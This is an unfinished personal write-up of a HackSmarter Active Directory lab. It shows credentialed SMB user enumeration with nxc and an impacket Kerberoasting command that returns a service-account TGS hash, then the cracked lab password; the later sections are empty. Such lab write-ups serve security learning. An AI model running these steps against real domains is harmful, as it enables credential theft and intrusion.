# Attacktive Directory
- Platform:  HACKSMARTER
- Link: 
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


%%
DOMAIN=hacksmarter.local
IP=10.1.206.165
USER=faraday
PASS=hacksmarter123
%%

#### Starting Credentials

```
faraday:hacksmarter123
```
## Enumeration 

#### Users emulate

```
 nxc smb "$IP" -u "$USER" -p "$PASS" --users 
SMB         10.1.206.165    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                         
SMB         10.1.206.165    445    DC01             [+] hacksmarter.local\faraday:hacksmarter123 
SMB         10.1.206.165    445    DC01             [-] Neo4J does not seem to be available on bolt://127.0.0.1:7687.
SMB         10.1.206.165    445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                                                                                                                                                                             
SMB         10.1.206.165    445    DC01             Administrator                 2025-09-18 22:40:20 0       Built-in account for administering the computer/domain                                                                                                                                                    
SMB         10.1.206.165    445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain                                                                                                                                                  
SMB         10.1.206.165    445    DC01             krbtgt                        2025-09-21 02:51:44 0       Key Distribution Center Service Account 
SMB         10.1.206.165    445    DC01             Goro                          2025-09-21 15:00:31 0       Loyal to a fault 
SMB         10.1.206.165    445    DC01             alt.svc                       2025-09-21 15:07:42 0       Trapped for eternity 
SMB         10.1.206.165    445    DC01             Yorinobu                      2025-09-21 15:12:44 0        
SMB         10.1.206.165    445    DC01             Hanako                        2025-09-21 14:59:03 0       Waiting at embers 
SMB         10.1.206.165    445    DC01             Faraday                       2025-09-21 15:06:45 0        
SMB         10.1.206.165    445    DC01             Smasher                       2025-09-21 15:01:20 0        
SMB         10.1.206.165    445    DC01             Soulkiller.svc                2025-09-21 15:30:13 0       Certificate managment for soulkiller AI 
SMB         10.1.206.165    445    DC01             Hellman                       2025-09-21 15:04:19 0        
SMB         10.1.206.165    445    DC01             kei.svc                       2025-09-21 15:05:16 0       Trapped for eternity 
SMB         10.1.206.165    445    DC01             Silverhand.svc                2025-09-21 15:03:10 0       Trapped for eternity 
SMB         10.1.206.165    445    DC01             Oda                           2025-09-21 15:02:14 0        
SMB         10.1.206.165    445    DC01             the_emperor                   2025-11-06 17:19:03 0        
SMB         10.1.206.165    445    DC01             [*] Enumerated 15 local users: HACKSMARTER

```

#### Kerbroasting

![](assets/Pasted%20image%2020270101155331.png)

```
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request                      
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName            Name     MemberOf  PasswordLastSet             LastLogon  Delegation 
------------------------------  -------  --------  --------------------------  ---------  ----------
AI/blackwall.hacksmarter.local  alt.svc            2025-09-21 23:07:42.894050  <never>               



[-] CCache file is not found. Skipping...
$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$a2887d245000d8a9b2827d54fcb1d877$ee0bfaabfdf05f254a08e5e8581b59e6bdb4803d87cee2107e06e3b377aaf5d602f1ce5355f002d8c23403cbe57455a186c22c1524a94964d4b25bf877bfef9fdd7eba5a68c2d7c77e36f432d189a25c171b32f8ffb40c22ab543d809ec3211b6b832d225d46f6d145404c8f41c16d6db3e67a2e448aa93184dd019b9a992935a9aeb3ef30153540a11dc069adaef1a4c0c9b6dbbdae8daf79cdd6bff28009e0af9da7ef45e53155615dcbbfd5b524d43201c42f8e9169a1555fc95c3e6e6b86c2051fa2acba7aafa769a1ceece8992a6715ccb82d8b4398a88bb2010e9a32f59cce89ec8eca21e32b6c2ec6370b5e53d6356728354a21dc90c2f195c0b0c98c613446a1b9028bded876f1550d057429653ab7b90fd1eacf5680e21da20073f536fb6ccec9a042fef22c1da54ac1c2a0bde73ed86ffcb895770484342b30cf263b679c2711ce6048e24b32c83d5c886d1d715e4ffad746b8ba4b60c04a16d9fd220951b19672dc662ec041fef5e454c0733636ec957f1b301b46f8e1abc3f7ac271cc67ab06b91142d7d11469c4b5d89852a67357247e086dc0eefbc4ce36f7528e2e1e4023471ac66a4a5b9818acbcfc0e5cdb67ea2f7710ef194e9d3c3a13fcfad8a90c48c3dbdbde280eeb27d7cb00ac18a762e45445707df2527af15e5b10af606ee1998e0fbd44060b48e874c77166886fbb7b4906c7eed603fa2a46af7acffa718007280dee232641e0b83453a4b929542609867626b374bac7df548cdcc01b8e918368a29ec58439377813d1aea3f30d174b8b4ff0f4e9692b75a57e85cbff807227a2db0b80f6dbb2405a8097d7e4503573d9fd552510497e08e4591d782aae905e810708861977881527c8d463b17a3b86fb21fb7521d7af83a9e8ec1406a532f53d48a1e93fde8b969a018934afb9bd2bd176f76be93376ba92768a077587851464d9290039fa07e3b0eed0105c834e2b9f1ebff8c47f7bdc9a9b65d3b1a4fb94a31f59aebf97700ea3407bccddc4cef58e50690c7d1765b11f2f325b04c0346a5697a0f941c8e5f42c9d1497271bc4949fd6c2ddf42a1a508e7e1489e1cfaa02f260ddf4aef82dd69fbf56f0f0bb933d9b233920d8eec39bbca37df424801dbf5e692e28e63aeaef7142948eafc66fe1c02aa7246e1eebe164bb5d047273ef531437475eea7b406d81d0f163e748536748c36242729e2c4548ecc2b76fe059077d7311aa09d37b5d427688d218df5bcce34740e0c4c835c788d3d7696b1e668c40508e9f605abe5ac08416f161661ecdd68d5498830030612eb08e4171e44d46d3f689455bd2d86959eba0a4a5825255790aba73b75ded9d680593e6e86d8e6f55d57a630c2aa960cae249a1904eb314d8d66149793a26118c1cb33df26207f05f930c8107a61fdbfd46f17a2d5a1aa2432d4c631fff9b2416f79aa15562e7a62a1702c16d6161f4889d50588e301291e7e9ce6b0999c4a1e8fad289c66f89797c7bb8c64b1e4766a399bd8505ee28fb1e82f38

```

```
alt.svc:babygirl1
```


### GenericAll
![](assets/Pasted%20image%2020270101160354.png)


## Initial Access 

## Post Exploitation 
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 


## References